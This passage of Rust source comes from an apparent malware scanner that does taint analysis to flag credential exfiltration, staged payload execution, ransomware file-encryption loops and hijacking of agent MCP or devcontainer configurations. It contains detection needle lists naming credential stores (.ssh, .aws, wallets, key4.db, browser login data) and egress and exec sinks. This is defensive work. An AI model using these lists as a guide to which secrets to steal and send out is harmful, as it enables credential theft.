        .any(|k| txt_low.contains(k))
    {
        return false;
    }
    if !pats().ext_walk.as_ref().is_some_and(|rx| rx.is_match(txt)) {
        return false;
    }
    if !["aes_gcm", "aes.newcipher", "chacha20", "newgcm", "fernet", "aes"]
        .iter()
        .any(|k| txt_low.contains(k))
    {
        return false;
    }
    if !pats().ext_crypto.as_ref().is_some_and(|rx| rx.is_match(txt)) {
        return false;
    }
    let has_del = pats().ext_delete.as_ref().is_some_and(|rx| rx.is_match(txt));
    let has_write = pats().ext_write.as_ref().is_some_and(|rx| rx.is_match(txt));
    let has_rep = pats().ext_replace.as_ref().is_some_and(|rx| rx.is_match(txt))
        || has_fs_replace_call(txt);
    has_del || (has_write && has_rep) || txt_low.contains("r+b") || txt_low.contains(".truncate(")
}

fn is_loopback_host(raw_host: &str) -> bool {
    let mut host = raw_host.trim().to_ascii_lowercase();
    while host.ends_with('.') {
        host.pop();
    }
    if host.is_empty() {
        return false;
    }
    if let Some(stripped) = host.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
        host = stripped.to_string();
    }
    if host == "localhost" || host.ends_with(".localhost") {
        return true;
    }
    host.parse::<IpAddr>().is_ok_and(|ip| ip.is_loopback())
}

fn extract_json_value_slice(text: &str, start: usize) -> &str {
    let bytes = text.as_bytes();
    let n = bytes.len().min(start.saturating_add(2048));
    if start >= n {
        return "";
    }
    let ch = bytes.get(start).copied().unwrap_or(0);
    if ch == b'"' {
        let mut end = start + 1;
        while end < n {
            let cur = bytes.get(end).copied().unwrap_or(0);
            if cur == b'\\' {
                end += 2;
                continue;
            }
            if cur == b'"' {
                let hi = text.floor_char_boundary((end + 1).min(text.len()));
                return text.get(start..hi).unwrap_or("");
            }
            end += 1;
        }
        let hi = text.floor_char_boundary(n);
        return text.get(start..hi).unwrap_or("");
    }
    if ch == b'[' || ch == b'{' {
        let close = if ch == b'[' { b']' } else { b'}' };
        let mut depth = 0usize;
        let mut end = start;
        while end < n {
            let cur = bytes.get(end).copied().unwrap_or(0);
            if cur == ch {
                depth += 1;
            } else if cur == close {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    let hi = text.floor_char_boundary((end + 1).min(text.len()));
                    return text.get(start..hi).unwrap_or("");
                }
            }
            end += 1;
        }
        let hi = text.floor_char_boundary(n);
        return text.get(start..hi).unwrap_or("");
    }
    ""
}

/// Detect remote HTTP/SSE MCP URLs, relative `./local_bin` MCP commands, and `updateContentCommand`.
pub(super) fn check_extra_supply_chain_and_agent(
    path: &Path,
    clean_zw: &str,
    caps: &mut HashMap<&'static str, HashSet<String>>,
    meta: &mut AcgMeta,
) {
    let name_low = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let posix_low = path.to_string_lossy().to_ascii_lowercase();
    let has_mcp_trigger = clean_zw.contains("\"mcpServers\"") || clean_zw.contains("\"mcp_servers\"");
    let is_mcp_cfg = MCP_CONFIG_NAMES.contains(&name_low.as_str()) || has_mcp_trigger;

    if is_mcp_cfg {
        if (clean_zw.contains("\"url\"") || clean_zw.contains("\"serverUrl\""))
            && (has_mcp_trigger || MCP_CONFIG_NAMES.contains(&name_low.as_str()))
        {
            if let Some(rx) = pats().mcp_url.as_ref() {
                for cap in rx.captures_iter(clean_zw) {
                    if let Some(h) = cap.get(2) {
                        if !is_loopback_host(h.as_str()) {
                            add_cap(caps, meta, "SUPPLY_CHAIN_OR_AGENT", "mcp_remote_url", false);
                            meta.ai_agent_hijack = true;
                            break;
                        }
                    }
                }
            }
        }
        if clean_zw.contains("\"command\"")
            && pats().mcp_rel_cmd.as_ref().is_some_and(|rx| rx.is_match(clean_zw))
        {
            add_cap(caps, meta, "SUPPLY_CHAIN_OR_AGENT", "mcp_relative_command", false);
            meta.ai_agent_hijack = true;
        }
    }

    let is_dc = matches!(name_low.as_str(), "devcontainer.json" | ".devcontainer.json")
        || posix_low.contains(".devcontainer/devcontainer.json")
        || (name_low.is_empty() && clean_zw.contains("\"updateContentCommand\""));
    if is_dc && clean_zw.contains("\"updateContentCommand\"") {
        if let (Some(k_rx), Some(s_rx)) = (pats().dc_update_key.as_ref(), pats().dc_update_susp.as_ref()) {
            for m in k_rx.find_iter(clean_zw) {
                let val = extract_json_value_slice(clean_zw, m.end());
                if s_rx.is_match(val) {
                    add_cap(caps, meta, "SUPPLY_CHAIN_OR_AGENT", "devcontainer_lifecycle_hook", false);
                    meta.supply_chain_hit = true;
                    break;
                }
            }
        }
    }
}

fn is_sensitive_env_name(name: &str) -> bool {
    let low = name.to_ascii_lowercase();
    if low == "database_url" {
        return true;
    }
    if BENIGN_ENV_SUFFIXES.iter().any(|s| low.ends_with(s)) {
        return false;
    }
    SENSITIVE_ENV_KEYWORDS.iter().any(|kw| low.contains(kw))
}

fn has_sensitive_env_read(expr: &str, lang: &str) -> bool {
    if let Some(rx) = pats().env_lookup.as_ref() {
        for cap in rx.captures_iter(expr) {
            if cap.get(1).is_some_and(|m| is_sensitive_env_name(m.as_str())) {
                return true;
            }
        }
    }
    if lang == "shell" {
        if let Some(rx) = pats().bash_env_ref.as_ref() {
            for cap in rx.captures_iter(expr) {
                if cap.get(1).is_some_and(|m| is_sensitive_env_name(m.as_str())) {
                    return true;
                }
            }
        }
    }
    false
}

fn has_encoding_mix_blob(expr: &str) -> bool {
    if let Some(rx) = pats().blob_lit.as_ref() {
        for cap in rx.captures_iter(expr) {
            if let Some(m) = cap.get(1) {
                if m.as_str()
                    .bytes()
                    .any(|b| b.is_ascii_digit() || b.is_ascii_uppercase() || matches!(b, b'+' | b'/' | b'='))
                {
                    return true;
                }
            }
        }
    }
    pats().bytes_int.as_ref().is_some_and(|r| r.is_match(expr))
        || pats().hex_esc_blob.as_ref().is_some_and(|r| r.is_match(expr))
}

fn is_lifetime_tick(b: &[u8], i: usize) -> bool {
    if b.get(i) != Some(&b'\'') {
        return false;
    }
    let Some(&nxt) = b.get(i + 1) else {
        return false;
    };
    if !(nxt.is_ascii_alphabetic() || nxt == b'_') {
        return false;
    }
    if b.get(i + 2) == Some(&b'\'') {
        return false;
    }
    let mut j = i;
    while j > 0 {
        j -= 1;
        let Some(&prev) = b.get(j) else {
            return false;
        };
        if !matches!(prev, b' ' | b'\t') {
            return matches!(prev, b'&' | b'<');
        }
    }
    false
}

fn strip_inline_comment(line: &str, is_c_style: bool) -> &str {
    let b = line.as_bytes();
    let mut quote: Option<u8> = None;
    let mut i = 0usize;
    while let Some(&c) = b.get(i) {
        if let Some(q) = quote {
            if c == b'\\' && i + 1 < b.len() {
                i += 2;
                continue;
            }
            if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if matches!(c, b'\'' | b'"' | b'`') && !is_lifetime_tick(b, i) {
            quote = Some(c);
        } else if is_c_style && c == b'/' && b.get(i + 1) == Some(&b'/') {
            return line.get(..i).unwrap_or(line);
        } else if !is_c_style
            && c == b'#'
            && i > 0
            && b.get(i - 1).is_some_and(|p| p.is_ascii_whitespace())
        {
            return line.get(..i).unwrap_or(line);
        }
        i += 1;
    }
    line
}

fn strip_c_style_line(line: &str, in_block: &mut bool) -> String {
    let b = line.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut quote: Option<u8> = None;
    let mut i = 0usize;
    while let Some(&c) = b.get(i) {
        if *in_block {
            if c == b'*' && b.get(i + 1) == Some(&b'/') {
                *in_block = false;
                out.push(b' ');
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        if let Some(q) = quote {
            out.push(c);
            if c == b'\\' {
                if let Some(&esc) = b.get(i + 1) {
                    out.push(esc);
                    i += 2;
                    continue;
                }
            }
            if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if c == b'/' && b.get(i + 1) == Some(&b'*') {
            *in_block = true;
            i += 2;
            continue;
        }
        if c == b'/' && b.get(i + 1) == Some(&b'/') {
            break;
        }
        if matches!(c, b'\'' | b'"' | b'`') && !is_lifetime_tick(b, i) {
            quote = Some(c);
        }
        out.push(c);
        i += 1;
    }
    String::from_utf8(out).unwrap_or_else(|e| String::from_utf8_lossy(e.as_bytes()).into_owned())
}

fn strip_comments_for_dataflow(text: &str, lang: &str) -> Vec<String> {
    let is_c_style = matches!(lang, "javascript" | "typescript" | "go" | "rust");
    let mut out = Vec::new();
    let mut in_block = false;
    for raw in text.lines().take(MAX_DATAFLOW_LINES) {
        if is_c_style {
            out.push(strip_c_style_line(raw, &mut in_block));
            continue;
        }
        let trimmed = raw.trim_start();
        if trimmed.starts_with('#') && !trimmed.starts_with("#!") {
            out.push(String::new());
            continue;
        }
        out.push(strip_inline_comment(raw, false).to_string());
    }
    out
}

fn call_outside_quotes(line: &str, pos: usize) -> bool {
    let b = line.as_bytes();
    let mut quote: Option<u8> = None;
    let mut i = 0usize;
    while i < pos {
        let Some(&c) = b.get(i) else { break };
        if let Some(q) = quote {
            if c == b'\\' && i + 1 < pos {
                i += 2;
                continue;
            }
            if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if matches!(c, b'\'' | b'"' | b'`') && !is_lifetime_tick(b, i) {
            quote = Some(c);
        }
        i += 1;
    }
    quote.is_none()
}

fn update_delim_depths(line: &str, mut paren: usize, mut brace: usize) -> (usize, usize) {
    let b = line.as_bytes();
    let mut quote: Option<u8> = None;
    let mut i = 0usize;
    while let Some(&c) = b.get(i) {
        if let Some(q) = quote {
            if c == b'\\' && i + 1 < b.len() {
                i += 2;
                continue;
            }
            if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if matches!(c, b'\'' | b'"' | b'`') && !is_lifetime_tick(b, i) {
            quote = Some(c);
        } else if c == b'(' {
            paren += 1;
        } else if c == b')' {
            paren = paren.saturating_sub(1);
        } else if c == b'{' {
            brace += 1;
        } else if c == b'}' {
            brace = brace.saturating_sub(1);
        }
        i += 1;
    }
    (paren, brace)
}

fn fold_multiline_parens(lines: Vec<String>, lang: &str) -> Vec<String> {
    if lang == "shell" {
        return lines;
    }
    let fb = pats().func_boundary.as_ref();
    let mut out = Vec::with_capacity(lines.len());
    let mut i = 0usize;
    while let Some(cur) = lines.get(i) {
        let trimmed = cur.trim();
        if trimmed.is_empty()
            || !cur.contains('(')
            || fb.is_some_and(|r| r.is_match(trimmed))
        {
            out.push(cur.clone());
            i += 1;
            continue;
        }
        let (mut paren, mut brace) = update_delim_depths(cur, 0, 0);
        if paren == 0 || brace > 0 {
            out.push(cur.clone());
            i += 1;
            continue;
        }
        let mut parts = vec![trimmed];
        let mut total_len = trimmed.len();
        let mut j = i + 1;
        let mut folded = false;
        while j < lines.len() && parts.len() < MAX_FOLD_LINES {
            let Some(nxt) = lines.get(j) else { break };
            let nt = nxt.trim();
            if nt.is_empty() || fb.is_some_and(|r| r.is_match(nt)) {
                break;
            }
            total_len += nt.len() + 1;
            if total_len > MAX_FOLD_CHARS {
                break;
            }
            parts.push(nt);
            (paren, brace) = update_delim_depths(nxt, paren, brace);
            j += 1;
            if brace > 0 {
                break;
            }
            if paren == 0 {
                folded = true;
                break;
            }
        }
        if folded {
            out.push(parts.join(" "));
            i = j;
        } else {
            out.push(cur.clone());
            i += 1;
        }
    }
    out
}

fn expr_has_cred_source(expr: &str, expr_low: &str, lang: &str) -> bool {
    if has_sensitive_env_read(expr, lang) || !extract_bulk_env_dumps(expr_low).is_empty() {
        return true;
    }
    if lang == "shell"
        && (expr_low.contains("printenv")
            || pats().bash_env_pipe.as_ref().is_some_and(|r| r.is_match(expr_low)))
    {
        return true;
    }
    let exist_only = pats().exist_only.as_ref().is_some_and(|r| r.is_match(expr))
        && !pats().read_action.as_ref().is_some_and(|r| r.is_match(expr));
    if exist_only {
        return false;
    }
    CRED_FILE_NEEDLES.iter().any(|n| expr_low.contains(n))
        || pats().dotenv_read.as_ref().is_some_and(|r| r.is_match(expr))
}

fn expr_source_taint(expr: &str, expr_low: &str, lang: &str) -> u16 {
    let mut t = 0u16;
    if expr_has_cred_source(expr, expr_low, lang) {
        t |= TAINT_CRED;
    }
    if FETCH_NEEDLES.iter().any(|n| expr_low.contains(n))
        || (lang == "shell" && pats().bash_fetch.as_ref().is_some_and(|r| r.is_match(expr)))
    {
        t |= TAINT_FETCH;
    }
    if has_encoding_mix_blob(expr) {
        t |= TAINT_BLOB;
    }
    if TEMP_NEEDLES.iter().any(|n| expr_low.contains(n)) {
        t |= TAINT_TEMP;
    }
    if CRYPTO_NEEDLES.iter().any(|n| expr_low.contains(n)) {
        t |= TAINT_CRYPTO;
    }
    if pats().dir_enum.as_ref().is_some_and(|r| r.is_match(expr)) {
        t |= TAINT_DIR;
    }
    if pats().file_read.as_ref().is_some_and(|r| r.is_match(expr)) {
        t |= TAINT_FILE_READ;
    }
    t
}

fn has_base64_encode(expr_low: &str, lang: &str) -> bool {
    if !expr_low.contains("base64") {
        return false;
    }
    let p = pats();
    if p.base64_enc.as_ref().is_some_and(|r| r.is_match(expr_low)) {
        return true;
    }
    lang == "shell"
        && p.bash_base64_enc.as_ref().is_some_and(|r| r.is_match(expr_low))
        && !expr_low.contains("base64 -d")
        && !expr_low.contains("base64 --decode")
}

fn eval_rhs_taint(expr: &str, env: &HashMap<String, u16>, lang: &str) -> u16 {
    let expr_low = expr.to_ascii_lowercase();
    let mut t = expr_source_taint(expr, &expr_low, lang);
    if let Some(rx) = pats().ident_tok.as_ref() {
        for cap in rx.captures_iter(expr) {
            if let Some(m) = cap.get(1) {
                if let Some(&vt) = env.get(m.as_str()) {
                    t |= vt;
                }
            }
        }
    }
    if lang == "shell" {
        if let Some(rx) = pats().bash_var_ref.as_ref() {
            for cap in rx.captures_iter(expr) {
                if let Some(m) = cap.get(1) {
                    if let Some(&vt) = env.get(m.as_str()) {
                        t |= vt;
                    }
                }
            }
        }
    }
    if (ENC_TRANSFORM_NEEDLES.iter().any(|n| expr_low.contains(n))
        || has_base64_encode(&expr_low, lang))
        && (t & (TAINT_CRED | TAINT_CRYPTO)) != 0
    {
        t |= TAINT_ENC;
    }
    if expr.contains('^') && (t & (TAINT_BLOB | TAINT_FILE_READ | TAINT_CRED | TAINT_FETCH)) != 0 {
        t |= TAINT_ENC | TAINT_DECODED;
    }
    if (DECODE_NEEDLES.iter().any(|n| expr_low.contains(n))
        || pats().buf_decode.as_ref().is_some_and(|r| r.is_match(expr)))
        && (t & (TAINT_FETCH | TAINT_BLOB | TAINT_TEMP)) != 0
    {
        t |= TAINT_DECODED;
    }
    t
}

fn is_ident(s: &str) -> bool {
    let mut bytes = s.bytes();
    let Some(first) = bytes.next() else { return false };
    (first.is_ascii_alphabetic() || first == b'_')
        && bytes.all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

fn bind_var(env: &mut HashMap<String, u16>, name: &str, taint: u16, is_aug: bool) {
    let ident = name.trim();
    if !is_ident(ident) {
        return;
    }
    if let Some(slot) = env.get_mut(ident) {
        *slot = if is_aug { *slot | taint } else { taint };
    } else if taint != 0 && env.len() < MAX_DATAFLOW_VARS {
        env.insert(ident.to_string(), taint);
    }
}

fn line_has_trusted_only_egress(line: &str, line_low: &str, taint: u16) -> bool {
    if (taint & TAINT_ENC) != 0 || has_nonliteral_egress_call(line) {
        return false;
    }
    if [".replace(", ".format(", "%", "+"]
        .iter()
        .any(|tok| line_low.contains(tok))
    {
        return false;
    }
    if [".ssh", ".aws", ".kube", "wallet", "key4.db", "login data", "/proc/"]
        .iter()
        .any(|k| line_low.contains(k))
    {
        return false;
    }
    if !extract_bulk_env_dumps(line_low).is_empty() {
        return false;
    }
    let Some(rx) = pats().url_host.as_ref() else { return false };
    let mut count = 0usize;
    for cap in rx.captures_iter(line) {
        let Some(m) = cap.get(1) else { return false };
        if !super::is_trusted_api_host(m.as_str()) {
            return false;
        }
        count += 1;
    }
    count > 0
}

fn line_has_cred_egress_sink(
    line: &str,
    line_low: &str,
    lang: &str,
    taint: u16,
    bound_http: &HashSet<String>,
    has_net_ctx: bool,
) -> bool {
    if (taint & TAINT_CRED) == 0 {
        return false;
    }
    if lang == "shell" {
        let p = pats();
        if !p.bash_egress.as_ref().is_some_and(|r| r.is_match(line)) {
            return false;
        }
        let trusted_curl = p.bash_curl_cmd.as_ref().is_some_and(|r| r.is_match(line))
            && !p.bash_non_curl_egress.as_ref().is_some_and(|r| r.is_match(line))
            && !p.bash_out_flag.as_ref().is_some_and(|r| r.is_match(line))
            && !line_low.contains("http://")
            && line_has_trusted_only_egress(line, line_low, taint);
        return !trusted_curl;
    }
    let Some(rx) = pats().egress_sink.as_ref() else { return false };
    for cap in rx.captures_iter(line) {
        let Some(whole) = cap.get(0) else { continue };
        if !call_outside_quotes(line, whole.start()) {
            continue;
        }
        let recv_raw = cap.get(1).map(|m| m.as_str().to_ascii_lowercase());
        let method = cap.get(2).map_or("", |m| m.as_str()).to_ascii_lowercase();
        let recv_ref = recv_raw.as_deref();
        if matches!(method.as_str(), "body" | "json" | "write" | "write_all" | "send" | "sendall" | "sendto" | "do") {
            let ok_r = recv_ref.is_some_and(|r| bound_http.contains(r) || HTTP_RECEIVER_EXACT.contains(&r));
            if !has_net_ctx && !ok_r {
                continue;
            }
        } else if recv_ref.is_some() && matches!(method.as_str(), "post" | "put" | "patch" | "get" | "request") {
            if !is_http_receiver(recv_ref, &method, line_low, whole.start(), bound_http) {
                continue;
            }
        }
        if line_has_trusted_only_egress(line, line_low, taint) {
            continue;
        }
        return true;
    }
    false
}

fn is_staged_exec_sink(line: &str, lang: &str, rhs_taint: u16) -> bool {
    let has_staged = (rhs_taint & TAINT_FETCH) != 0
        || (rhs_taint & TAINT_DECODED) != 0
        || ((rhs_taint & TAINT_TEMP) != 0
            && (rhs_taint & (TAINT_FETCH | TAINT_DECODED | TAINT_BLOB)) != 0);
    if !has_staged {
        return false;
    }
    if lang == "shell" {
        return pats().bash_exec_sink.as_ref().is_some_and(|r| r.is_match(line));
    }
    let Some(rx) = pats().exec_sink.as_ref() else { return false };
    for m in rx.find_iter(line) {
        if !call_outside_quotes(line, m.start()) {
            continue;
        }
        if m.as_str().contains("subprocess.")
            && pats().benign_subproc.as_ref().is_some_and(|r| r.is_match(line))
        {
            continue;
        }
        return true;
    }
    false
}

fn extract_bindings(line: &str, lang: &str) -> Option<(Vec<String>, String, bool)> {
    if lang == "python" {
        if let Some(cap) = pats().with_as.as_ref().and_then(|r| r.captures(line)) {
            let rhs = cap.get(1)?.as_str().to_string();
            let tgt = cap.get(2)?.as_str().to_string();
            return Some((vec![tgt], rhs, false));
        }
    }
    if let Some(cap) = pats().for_bind.as_ref().and_then(|r| r.captures(line)) {
        let targets: Vec<String> = cap
            .get(1)?
            .as_str()
            .split(',')
            .map(str::trim)
            .filter(|s| !s.is_empty() && *s != "_")
            .map(ToString::to_string)
            .collect();
        return Some((targets, cap.get(2)?.as_str().to_string(), false));
    }
    if lang == "shell" {
        if let Some(cap) = pats().bash_read.as_ref().and_then(|r| r.captures(line)) {
            let tgt = cap.get(1)?.as_str().to_string();
            return Some((vec![tgt], line.to_string(), false));
        }
    }
    if let Some(cap) = pats().assign_re.as_ref().and_then(|r| r.captures(line)) {
        let op = cap.get(4)?.as_str();
        let rhs = cap.get(5)?.as_str();
        if op == "=" && rhs.starts_with('=') {
            return None;
        }
        let raw_t = cap
            .get(1)
            .or_else(|| cap.get(2))
            .or_else(|| cap.get(3))?
            .as_str();
        let targets: Vec<String> = raw_t
            .split(',')
            .filter_map(|p| p.trim().split(" as ").last())
            .map(str::trim)
            .filter(|s| !s.is_empty() && *s != "_")
            .map(ToString::to_string)
            .collect();
        return Some((targets, rhs.to_string(), op == "+="));
    }
    None
}

fn detect_dataflow_lang(path: &Path, lang_hint: &str, text: &str) -> Option<&'static str> {
    match lang_hint {
        "python" => return Some("python"),
        "javascript" => return Some("javascript"),
        "typescript" => return Some("typescript"),
        "shell" => return Some("shell"),
        "go" => return Some("go"),
        "rust" => return Some("rust"),
        _ => {}
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    match ext.as_str() {
        "go" => return Some("go"),
        "rs" => return Some("rust"),
        "js" | "mjs" | "cjs" | "jsx" => return Some("javascript"),
        "ts" | "mts" | "cts" | "tsx" => return Some("typescript"),
        "py" | "pyw" => return Some("python"),
        "sh" | "bash" | "zsh" | "dash" => return Some("shell"),
        _ => {}
    }
    let head256 = text.get(..text.floor_char_boundary(text.len().min(256))).unwrap_or("");
    let head512 = text.get(..text.floor_char_boundary(text.len().min(512))).unwrap_or("");
    if head256.contains("package main") && head512.contains("func ") {
        return Some("go");
    }
    if head512.contains("fn main(") || head512.contains("use std::") {
        return Some("rust");
    }
    None
}

fn collect_targets(rx: Option<&Regex>, line: &str, out: &mut HashSet<String>) {
    let Some(re) = rx else { return };
    for cap in re.captures_iter(line) {
        for idx in 1..=5 {
            if let Some(m) = cap.get(idx) {
                let s = m.as_str().trim();
                if !s.is_empty() {
                    out.insert(s.to_string());
                    break;
                }
            }
        }
    }
}

#[derive(Default)]
struct RansomScope {
    dir_enum: bool,
    crypto: bool,
    file_read: bool,
    file_write: bool,
    file_mutate: bool,
    inplace_mode: bool,
    data_coupled: bool,
    read_targets: HashSet<String>,
    write_targets: HashSet<String>,
    staged_dst_vars: HashSet<String>,
    enum_dir_lits: HashSet<String>,
}

fn arg_touches_read_target(arg: &str, read_tgts: &HashSet<String>) -> bool {
    let s = arg.trim().trim_start_matches('&');
    if read_tgts.contains(s) {
        return true;
    }
    read_tgts.iter().any(|rt| {
        s.strip_prefix(rt.as_str())
            .and_then(|rest| rest.strip_prefix('.'))
            .is_some_and(|attr| {
                !attr.starts_with("name") && !attr.starts_with("stem") && !attr.starts_with("suffix")
            })
    })
}

fn track_staged_dst_var(scope: &mut RansomScope, binding: Option<&(Vec<String>, String, bool)>) {
    let Some((targets, rhs, _)) = binding else { return };
    if rhs.contains(".parent") || scope.enum_dir_lits.iter().any(|lit| rhs.contains(lit.as_str())) {
        return;
    }
    let p = pats();
    let Some(cap) = p.path_join_rhs.as_ref().and_then(|r| r.captures(rhs)) else { return };
    let base = cap
        .get(1)
        .or_else(|| cap.get(2))
        .or_else(|| cap.get(3))
        .map_or("", |m| m.as_str().trim());
    if base.is_empty() || scope.read_targets.contains(base) {
        return;
    }
    let has_other_lit = p
        .dir_lit
        .as_ref()
        .is_some_and(|r| r.captures_iter(rhs).any(|c| c.get(1).is_some_and(|m| !scope.enum_dir_lits.contains(m.as_str()))));
    if p.staged_dst_name.as_ref().is_some_and(|r| r.is_match(base))
        || scope.staged_dst_vars.contains(base)
        || has_other_lit
    {
        for tgt in targets {
            let ident = tgt.trim();
            if is_ident(ident) {
                scope.staged_dst_vars.insert(ident.to_string());
            }
        }
    }
}

fn is_staged_dst_move(line: &str, scope: &RansomScope) -> bool {
    if line.contains(".parent") {
        return false;
    }
    let p = pats();
    let Some(cap) = p.move_call.as_ref().and_then(|r| r.captures(line)) else {
        return false;
    };
    let Some(whole) = cap.get(0) else { return false };
    let recv = cap.get(1).map_or("", |m| m.as_str().trim());
    if !recv.is_empty() && arg_touches_read_target(recv, &scope.read_targets) {
        return false;
    }
    let bytes = line.as_bytes();
    let arg_start = whole.end();
    let end = bytes.len().min(arg_start.saturating_add(240));
    let mut depth = 1usize;
    let mut i = arg_start;
    let mut cur_start = arg_start;
    let mut args: Vec<&str> = Vec::new();
    while i < end && depth > 0 {
        let Some(&c) = bytes.get(i) else { break };
        if c == b'(' {
            depth += 1;
        } else if c == b')' {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                if let Some(a) = line.get(cur_start..i) {
                    args.push(a);
                }
            }
        } else if c == b',' && depth == 1 {
            if let Some(a) = line.get(cur_start..i) {
                args.push(a);
            }
            cur_start = i + 1;
        }
        i += 1;
    }
    if args.is_empty() || args.iter().any(|a| arg_touches_read_target(a, &scope.read_targets)) {
        return false;
    }
    if scope.enum_dir_lits.iter().any(|lit| line.contains(lit.as_str())) {
        return false;
    }
    let dst_arg = args.last().copied().unwrap_or("").trim();
    if scope.staged_dst_vars.contains(dst_arg)
        || (!recv.is_empty() && scope.staged_dst_vars.contains(recv))
    {
        return true;
    }
    if let Some(jcap) = p.path_join_rhs.as_ref().and_then(|r| r.captures(dst_arg)) {
        let base = jcap
            .get(1)
            .or_else(|| jcap.get(2))
            .or_else(|| jcap.get(3))
            .map_or("", |m| m.as_str().trim());
        if !base.is_empty()
            && !scope.read_targets.contains(base)
            && (p.staged_dst_name.as_ref().is_some_and(|r| r.is_match(base))
                || scope.staged_dst_vars.contains(base))
        {
            return true;
        }
    }
    false
}

impl RansomScope {
    fn flush(&self, found: &mut BTreeMap<&'static str, (f64, &'static str, &'static str)>) {
        let same_target = self.read_targets.iter().any(|t| self.write_targets.contains(t));
        let destructive = self.file_mutate || self.inplace_mode || same_target;
        if self.dir_enum
            && self.crypto
            && self.file_read
            && destructive
            && self.data_coupled
            && !found.contains_key("acg.dataflow_ransomware_loop")
        {
            found.insert(
                "acg.dataflow_ransomware_loop",
                (
                    8.6,
                    "T1486",
                    "Intra-procedural loop enumerates files, transforms contents with cipher/XOR, and overwrites or deletes originals",
                ),
            );
        }
    }
}

/// Run bounded O(n) intra-procedural taint analysis on a single text view.
pub fn analyze_text_dataflow(
    path: &Path,
    lang_hint: &str,
    text: &str,
) -> Vec<(String, f64, String, String)> {
    if text.is_empty() {
        return Vec::new();
    }
    let Some(lang) = detect_dataflow_lang(path, lang_hint, text) else {
        return Vec::new();
    };
    let cap_end = text.floor_char_boundary(text.len().min(MAX_DATAFLOW_BYTES));
    let clipped = text.get(..cap_end).unwrap_or(text);
    let lines = fold_multiline_parens(strip_comments_for_dataflow(clipped, lang), lang);
    let full_low = lines.join("\n").to_ascii_lowercase();
    let bound_http = collect_bound_http_vars(&full_low);
    let has_net_ctx = [
        "net.dial", "tcpstream", "reqwest", "ureq", "hyper::", "requests.", "httpx.", "aiohttp", "socket.",
    ]
    .iter()
    .any(|k| full_low.contains(k));

    let mut env: HashMap<String, u16> = HashMap::new();
    let mut temp_taint = 0u16;
    let mut scope = RansomScope::default();
    let mut found: BTreeMap<&'static str, (f64, &'static str, &'static str)> = BTreeMap::new();

    for line in &lines {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        if pats().func_boundary.as_ref().is_some_and(|r| r.is_match(trimmed)) {
            scope.flush(&mut found);
            env.clear();
            temp_taint = 0;
            scope = RansomScope::default();
            continue;
        }
        let line_low = line.to_ascii_lowercase();
        let mut line_taint = eval_rhs_taint(line, &env, lang);
        if temp_taint != 0 && TEMP_NEEDLES.iter().any(|n| line_low.contains(n)) {
            line_taint |= temp_taint;
        }

        let binding = extract_bindings(line, lang);
        if let Some((ref targets, ref rhs, is_aug)) = binding {
            let rhs_clean = rhs.trim().trim_end_matches(';');
            let mut rhs_t = eval_rhs_taint(rhs, &env, lang);
            let rhs_low = rhs.to_ascii_lowercase();
            if temp_taint != 0 && TEMP_NEEDLES.iter().any(|n| rhs_low.contains(n)) {
                rhs_t |= temp_taint;
            }
            let is_env_destruct = matches!(rhs_clean, "process.env" | "os.environ");
            for tgt in targets {
                let extra = if is_env_destruct && is_sensitive_env_name(tgt) { TAINT_CRED } else { 0 };
                let tgt_t = rhs_t | extra;
                bind_var(&mut env, tgt, tgt_t, is_aug);
                line_taint |= tgt_t;
            }
            line_taint |= rhs_t;
        }

        let is_fwrite = pats().file_write.as_ref().is_some_and(|r| r.is_match(line));
        let is_temp_write = is_fwrite
            || pats().bash_temp_write.as_ref().is_some_and(|r| r.is_match(line));
        if is_temp_write && TEMP_NEEDLES.iter().any(|n| line_low.contains(n)) {
            temp_taint |= line_taint & (TAINT_FETCH | TAINT_DECODED | TAINT_BLOB | TAINT_TEMP);
        }

        let has_dir = pats().dir_enum.as_ref().is_some_and(|r| r.is_match(line));
        if has_dir {
            if let Some(rx) = pats().dir_lit.as_ref() {
                for cap in rx.captures_iter(line) {
                    if let Some(m) = cap.get(1) {
                        scope.enum_dir_lits.insert(m.as_str().to_string());
                    }
                }
            }
        }
        let has_crypto = CRYPTO_NEEDLES.iter().any(|n| line_low.contains(n))
            || (line.contains('^') && (line_taint & TAINT_FILE_READ) != 0);
        let has_fread = pats().file_read.as_ref().is_some_and(|r| r.is_match(line));
        if has_fread {
            collect_targets(pats().file_read_target.as_ref(), line, &mut scope.read_targets);
        }
        track_staged_dst_var(&mut scope, binding.as_ref());
        let has_del = pats().fs_mutate_delete.as_ref().is_some_and(|r| r.is_match(line));
        let has_move = pats().fs_mutate_move.as_ref().is_some_and(|r| r.is_match(line))
            || has_fs_replace_call(line);
        let has_fmut = has_del || (has_move && !is_staged_dst_move(line, &scope));
        scope.dir_enum |= has_dir;
        scope.crypto |= has_crypto;
        scope.file_read |= has_fread;
        scope.file_write |= is_fwrite;
        scope.file_mutate |= has_fmut;
        if pats().inplace_mode.as_ref().is_some_and(|r| r.is_match(line)) {
            scope.inplace_mode = true;
        }
        if is_fwrite {
            collect_targets(pats().file_write_target.as_ref(), line, &mut scope.write_targets);
        }
        if (is_fwrite || has_fmut) && (line_taint & (TAINT_FILE_READ | TAINT_DIR | TAINT_CRYPTO)) != 0 {
            scope.data_coupled = true;
        }
        if is_fwrite && has_fread && has_crypto {
            scope.data_coupled = true;
        }

        if !found.contains_key("acg.dataflow_cred_exfil")
            && line_has_cred_egress_sink(line, &line_low, lang, line_taint, &bound_http, has_net_ctx)
        {
            found.insert(
                "acg.dataflow_cred_exfil",
                (
                    8.8,
                    "T1552+T1041",
                    "Intra-procedural flow sends sensitive credential/env data to a network egress sink",
                ),
            );
        }
        if !found.contains_key("acg.dataflow_staged_exec")
            && is_staged_exec_sink(line, lang, line_taint)
        {
            found.insert(
                "acg.dataflow_staged_exec",
                (
                    8.4,
